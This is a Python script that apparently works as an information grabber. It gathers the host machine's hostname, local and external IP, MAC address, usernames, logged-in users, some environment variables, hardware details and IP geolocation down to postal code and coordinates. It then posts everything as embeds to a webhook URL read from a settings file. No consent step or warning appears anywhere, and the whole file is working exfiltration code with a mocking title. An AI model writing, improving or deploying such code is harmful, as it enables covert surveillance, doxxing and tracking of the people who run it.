import requests
import socket
import platform
import os
import json
import getpass
import uuid
import psutil
import time
import sys
import math

# === LOAD SETTINGS ===
with open("Settings.json", "r", encoding="utf-8") as f:
    config_data = json.load(f)
WEBHOOK_URL = config_data["WEBHOOK_URL"]["URL"]

# === GATHER SYSTEM INFO ===
def get_system_info():
    info = {}
    try:
        info.update({
            "Hostname": socket.gethostname(),
            "Local IP": socket.gethostbyname(socket.gethostname()),
            "OS": platform.system(),
            "OS Version": platform.version(),
            "OS Release": platform.release(),
            "Architecture": platform.machine(),
            "Processor": platform.processor(),
            "Python Version": platform.python_version(),
            "Username (os.getlogin)": os.getlogin(),
            "Username (getpass)": getpass.getuser(),
            "MAC Address": ':'.join(['{:02x}'.format((uuid.getnode() >> ele) & 0xff) 
                                     for ele in range(0,8*6,8)][::-1]),
            "CPU Cores": psutil.cpu_count(logical=True),
            "Physical CPU Cores": psutil.cpu_count(logical=False),
            "CPU Frequency": f"{psutil.cpu_freq().current:.2f} MHz",
            "RAM Total": f"{psutil.virtual_memory().total / (1024**3):.2f} GB",
            "RAM Available": f"{psutil.virtual_memory().available / (1024**3):.2f} GB",
            "Disk Total": f"{psutil.disk_usage('/').total / (1024**3):.2f} GB",
            "Disk Used": f"{psutil.disk_usage('/').used / (1024**3):.2f} GB",
            "Disk Free": f"{psutil.disk_usage('/').free / (1024**3):.2f} GB",
            "Boot Time": time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(psutil.boot_time())),
            "Logged-in Users": ', '.join([u.name for u in psutil.users()]),
            "Environment Variables": ', '.join([f"{k}={v}" for k, v in os.environ.items() if k in ["PATH","USERPROFILE","TEMP","HOME"]]),
            "Terminal": os.environ.get("TERM","N/A"),
            "Current Working Dir": os.getcwd(),
            "Uptime (Seconds)": f"{time.time() - psutil.boot_time():.0f}",
            "Python Executable": sys.executable,
            "Python Implementation": platform.python_implementation(),
        })

        # External IP
        try:
            external_ip = requests.get('https://api.ipify.org', timeout=5).text
            info["External IP"] = external_ip
        except:
            info["External IP"] = "Unavailable"

    except Exception as e:
        info["Error"] = str(e)
    return info

# === GET GEOLOCATION ===
def get_location():
    try:
        response = requests.get("https://ipinfo.io/json", timeout=5)
        if response.status_code == 200:
            data = response.json()
            loc = data.get("loc", "")
            city = data.get("city", "Unknown")
            region = data.get("region", "Unknown")
            country = data.get("country", "Unknown")
            org = data.get("org", "Unknown")
            postal = data.get("postal", "Unknown")
            latitude, longitude = loc.split(",") if loc else ("N/A", "N/A")
            return {
                "City": city,
                "Region": region,
                "Country": country,
                "Postal": postal,
                "Org": org,
                "Latitude": latitude,
                "Longitude": longitude
            }
    except Exception as e:
        return {"Location Error": str(e)}
    return {"Location": "Unavailable"}

# === SPLIT DICTIONARY INTO N PARTS ===
def split_dict_n_parts(d, n=3):
    items = list(d.items())
    total_items = len(items)
    part_size = math.ceil(total_items / n)
    chunks = []
    for i in range(0, total_items, part_size):
        chunks.append(dict(items[i:i+part_size]))
    return chunks

# === SEND MULTIPLE EMBEDS ===
def send_embeds(info_dict, n_parts=3):
    chunks = split_dict_n_parts(info_dict, n_parts)
    for idx, chunk in enumerate(chunks):
        fields = [{"name": f"**{k}**", "value": f"`{v}`", "inline": False} for k, v in chunk.items()]
        # Extra spacing to make embed taller
        fields.append({"name": "\u200b", "value": "\u200b", "inline": False})

        embed = {
            "title": f"🏳️‍🌈 BOYKISSER LOG SYSTEM 🏳️‍🌈 (Part {idx+1})",
            "description": "🏳️‍🌈 HAVE FUN FEMBOYS 🏳️‍🌈",
            "color": 0xFFC0CB,  # Pink
            "fields": fields,
            "footer": {"text": "Sent via Python"}
        }

        payload = {"embeds": [embed]}

        try:
            response = requests.post(WEBHOOK_URL, json=payload)
            if response.status_code in [200, 204]:
                print(f"✅ Embed part {idx+1} sent successfully.")
            else:
                print(f"❌ Embed part {idx+1} error: {response.status_code} - {response.text}")
        except Exception as e:
            print(f"Failed to send embed part {idx+1}: {e}")

# === MAIN ===
if __name__ == "__main__":
    system_info = get_system_info()
    location_info = get_location()
    system_info.update(location_info)
    send_embeds(system_info, n_parts=3)
